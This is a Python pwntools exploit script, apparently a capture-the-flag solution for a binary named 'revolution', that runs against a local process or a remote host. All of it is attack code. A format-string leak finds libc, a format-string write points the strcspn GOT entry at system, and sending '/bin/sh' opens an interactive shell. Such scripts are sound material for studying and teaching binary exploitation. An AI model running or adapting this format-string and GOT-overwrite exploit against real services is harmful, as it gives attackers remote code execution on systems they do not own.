from pwn import *

context.arch = "amd64"
context.log_level = "info"
exe = "./revolution"
e = ELF(exe, checksec=False)
libc = ELF(args.LIBC or "/lib/x86_64-linux-gnu/libc.so.6", checksec=False)

STRCSPN_GOT = e.got["strcspn"]
LIBC_RET_ARG = 73
LIBC_RET_OFF = 0x2a1ca


def main():
    io = remote(args.HOST, int(args.PORT)) if args.REMOTE else process(exe)
    io.recvuntil(b"score> ")

    # libc leak
    io.sendline(b"%%%d$p" % LIBC_RET_ARG)
    leak = int(io.recvline().strip(), 16)
    if args.REMOTE or args.OFF:
        libc.address = leak - int(args.OFF or str(LIBC_RET_OFF), 0)
    else:
        libc.address = io.libc.address
        log.info("measured arg%d off = %#x" % (LIBC_RET_ARG, leak - libc.address))
    system = libc.sym["system"]
    log.success("leak=%#x libc=%#x system=%#x" % (leak, libc.address, system))

    # strcspn@GOT = system
    io.recvuntil(b"score> ")
    payload = b"%7$w".ljust(8, b"A") + p64(STRCSPN_GOT) + p64(system)
    io.send(payload + b"\n")
    io.recvuntil(b"score> ")

    # trigger
    io.sendline(b"/bin/sh")
    io.interactive()


if __name__ == "__main__":
    main()
